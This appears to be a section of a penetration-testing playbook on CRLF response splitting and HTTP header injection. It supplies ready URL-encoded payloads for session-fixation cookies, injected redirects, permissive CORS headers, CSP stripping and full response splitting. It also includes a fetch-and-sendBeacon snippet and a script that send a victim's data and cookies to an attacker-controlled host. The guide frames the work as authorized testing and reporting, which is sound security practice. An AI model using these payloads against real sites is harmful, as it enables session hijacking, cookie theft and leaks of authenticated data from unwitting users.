# Response Splitting & Header Injection

How to turn a confirmed CR/LF-in-a-header into each concrete attack. Assumes
you've proven a marker header lands (`03` A1). Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## 1. Inject arbitrary headers

Once one `CRLF` + header line survives, you can add any header. The impact is
entirely which header you add. Build the value as:
```
‹original-value›%0d%0a‹Header-Name›:%20‹value›
```
Chain multiple with more `%0d%0a`:
```
?x=1%0d%0aX-One:a%0d%0aX-Two:b%0d%0aX-Three:c
```
⚑ Everything after your first break is your lines **until** the server appends
its own trailing headers — order matters for duplicate-header override (§6).

---

## 2. `Set-Cookie` injection, fixation & overwrite ★

**Plant a cookie:**
```
?lang=en%0d%0aSet-Cookie:%20SESSION=‹attacker-known-sid›;%20Path=/
```

**Session fixation flow:**
1. Obtain/choose a session id the attacker already knows (`attacker-known-sid`).
2. Send the victim the CRLF link that sets it in their browser.
3. Victim logs in; the app binds authentication to the *fixed* id.
4. Attacker uses the same id → authenticated as the victim.
   - Works only if the app does **not** rotate the session id on login (test:
     does `Set-Cookie` change after auth?).

**Overwrite a security cookie** (disable CSRF, flip a feature flag, clear consent):
```
%0d%0aSet-Cookie:%20csrf_token=;%20Max-Age=0
%0d%0aSet-Cookie:%20feature_admin=1;%20Path=/
```

**Scope to parent domain** (affect sibling apps — cookie tossing):
```
%0d%0aSet-Cookie:%20pref=x;%20Domain=.‹parent›;%20Path=/
```

---

## 3. `Location` injection → open redirect ★

Add a redirect where none existed, or override the intended one:
```
?next=/home%0d%0aLocation:%20https://‹your-host›
```
To make the browser *follow* it reliably, pair with a 302 via a mini-split:
```
?x=1%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 302 Found%0d%0aLocation:https://‹your-host›%0d%0a%0d%0a
```
⚑ If the app already sends a `Location`, a **duplicate** `Location` may be
honored first-or-last depending on the client; test both orders. If only the
value (not the break) is attacker-controlled → it's a plain open redirect
(`../open-redirect`), still reportable.

---

## 4. CORS header injection (ACAO) ★

Inject an allow-origin that trusts your site plus credentials, turning any
authenticated endpoint into a cross-origin data leak:
```
?x=1%0d%0aAccess-Control-Allow-Origin:%20https://‹your-host›%0d%0aAccess-Control-Allow-Credentials:%20true
```
Then from `your-host`:
```js
fetch('https://‹target›/api/me',{credentials:'include'})
  .then(r=>r.text()).then(d=>navigator.sendBeacon('//‹your-host›/x',d));
```
⚑ `Access-Control-Allow-Credentials: true` is incompatible with ACAO `*` — you
must reflect a specific origin (yours). See `../cors` for preflight nuances and
when the browser will actually expose the body.

---

## 5. CSP strip / weaken

A CSP is enforced by the browser from the response header. Inject a permissive
policy to neutralize an otherwise-blocking CSP and enable inline script for a
chained reflected/stored XSS:
```
%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'%20'unsafe-eval'
```
⚑ If the app already sends a CSP, browsers **intersect** multiple CSP headers
(the most restrictive wins) — a *weaker* injected CSP generally does **not**
loosen the existing one. Where it helps: the app sets **no** CSP and you add
markup, or you inject a `Content-Security-Policy-Report-Only` to exfil nonce
data, or the stack mis-emits and your header is the only one. Also usable to
**break** a page (DoS of functionality) by injecting a strict policy.

Related security-header forges (duplicate-override dependent): `X-Frame-Options:
ALLOWALL` (enable clickjacking), `Strict-Transport-Security: max-age=0`,
`X-XSS-Protection: 0`.

---

## 6. Content-Length games & duplicate headers

**`Content-Length: 0`** makes the client/cache stop reading the server's real
body, so only the body you append after `CRLFCRLF` is shown:
```
?x=1%0d%0aContent-Length:0%0d%0a%0d%0a<script>print()</script>
```

**Duplicate headers / override.** Injecting a second copy of a header the server
also sends exploits parser disagreement:
- **Last-wins** stacks: your later `Content-Type: text/html` overrides the app's
  `application/json` → an injected body renders as HTML.
- **First-wins** stacks: place yours *before* reflection point (position via
  where the sink sits in the response).
- Cache vs browser may disagree → cache-poisoning primitive.

**Chunked override** to place an exact payload past Content-Length filters:
```
%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg onload=alert(document.domain)>%0d%0a0%0d%0a
```
(`23` hex = 35 bytes; terminate with a `0`-length chunk.)

---

## 7. Full response splitting → reflected XSS ★

The marquee escalation. Two shapes:

**(a) Single-response body injection** (server emits no body of its own):
```
?x=1%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
```

**(b) Two-response split** (de-sync a cache/proxy so the *next* request gets
your forged response):
```
?x=1%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0aContent-Length:52%0d%0a%0d%0a<script>document.location='//‹your-host›/'+document.cookie</script>
```
⚑ The injected body runs in the **target's origin** → full XSS impact: it's not
"reflected text", it's script execution with the victim's cookies/DOM. Escalate
exactly as in `../xss` (`10-exploitation-and-impact.md`): read CSRF token, act
in-session, ATO. Keep the PoC `print()`/`document.domain` for client work.

Why this beats ordinary reflected XSS: it works even when the body is
HTML-encoded, because you're injecting a *new* header block + body rather than
breaking out of HTML context. It also bypasses `X-Content-Type-Options` and can
disable `X-XSS-Protection` inline.

---

## 8. Putting it together — a decision shortcut

| You want… | Inject | File |
|-----------|--------|------|
| Prove the bug | one marker header | `03` A1 |
| Session takeover (no rotation) | `Set-Cookie` fixation | §2, `06` |
| Phish / redirect | `Location` or `Refresh` | §3 |
| Read authed data cross-origin | ACAO + credentials | §4, `../cors` |
| Script execution | split → body + `Content-Type:text/html` | §7, `../xss` |
| Persist to all users | cache-control + split | `../web-cache` |
| Clickjack a protected page | `X-Frame-Options` override | §5, `../clickjacking` |

> Every one of these is driven by the same confirmed primitive — a CR/LF that
> survives into a response header. Pick the highest rung you can demonstrate
> safely and report that.
